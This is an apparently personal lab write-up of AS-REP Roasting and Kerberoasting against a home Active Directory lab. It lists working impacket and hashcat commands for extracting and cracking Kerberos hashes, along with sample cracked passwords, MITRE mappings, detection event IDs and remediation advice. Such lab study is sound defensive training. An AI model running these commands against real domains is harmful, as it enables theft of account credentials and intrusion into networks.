# 03 — AS-REP Roasting & Kerberoasting (Lab)

#active-directory #redteam #kerberos #t1558

## Lab Setup
- Domain: `lab.local`
- DC: `WIN-P1ME9Q5MFDR.lab.local` (`172.20.10.5`, bridged)
- Attacker: Kali Linux
- Targets:
  - `pathan` (DoesNotRequirePreAuth = True)
  - `svc_sql` (SPN: `MSSQLSvc/lab.local:1433`)

## 1. AS-REP Roasting
### Commands
```bash
echo "pathan" > user.txt
impacket-GetNPUsers lab.local/ -dc-ip 172.20.10.5 -usersfile user.txt -format hashcat -outputfile asrep.hash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt

Output
Hash type: $krb5asrep$23$pathan@LAB.LOCAL:...

Cracked password: Password123

Why it worked
pathan had "Do not require Kerberos preauthentication" enabled. The DC returned an AS-REP encrypted with pathan's password hash without requiring preauth, allowing offline cracking.

MITRE ATT&CK
T1558.004 — Steal or Forge Kerberos Tickets: AS-REP Roasting

Telemetry (DC Security Log)
Event ID 4768 — A Kerberos authentication ticket (TGT) was requested

Event ID 4625 — If failed logon attempts occur during testing

2. Kerberoasting
Commands
bash
impacket-GetUserSPNs lab.local/pathan:Password123 -dc-ip 172.20.10.5 -request -outputfile kerb.hash
cat kerb.hash
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
Output
SPN enumerated: MSSQLSvc/lab.local:1433 → svc_sql

Hash type: $krb5tgs$23$*svc_sql$LAB.LOCAL$...

Cracked password: Password123

Why it worked
svc_sql had an SPN registered and a weak password. Any authenticated domain user (pathan) can request a service ticket (TGS) for that SPN; the DC encrypts it with svc_sql's password hash, enabling offline cracking.

MITRE ATT&CK
T1558.003 — Steal or Forge Kerberos Tickets: Kerberoasting

Telemetry (DC Security Log)
Event ID 4769 — A Kerberos service ticket was requested

Event ID 4771 — Kerberos pre-authentication failed (if applicable)

3. Issues Encountered
KRB_AP_ERR_SKEW (Clock skew too great) during GetUserSPNs: Kerberos requires clocks within 5 minutes. Lab VMs (VirtualBox bridged) had clock drift. Fix: disable VirtualBox time sync on DC, sync Kali via rdate -n <DC_IP> or faketime.

4. Remediation (Defensive)
AS-REP: Do not enable "Do not require Kerberos preauthentication" unless required. Audit accounts with DoesNotRequirePreAuth = True.

Kerberoasting: Use strong, long passwords (25+ chars) for service accounts; use gMSA (Group Managed Service Accounts); monitor Event ID 4769 for anomalous TGS requests.

Detection: Alert on 4768/4769 spikes from single source, or TGS requests for sensitive SPNs from non-service hosts.

5. What I Learned
How Kerberos preauth misconfiguration enables offline AS-REP cracking.

How SPNs on weak service accounts enable Kerberoasting.

Why Kerberos requires time sync (clock skew > 5 min breaks TGS requests).

How to map both attacks to MITRE T1558.004 / T1558.003 and Windows Event IDs 4768 / 4769.
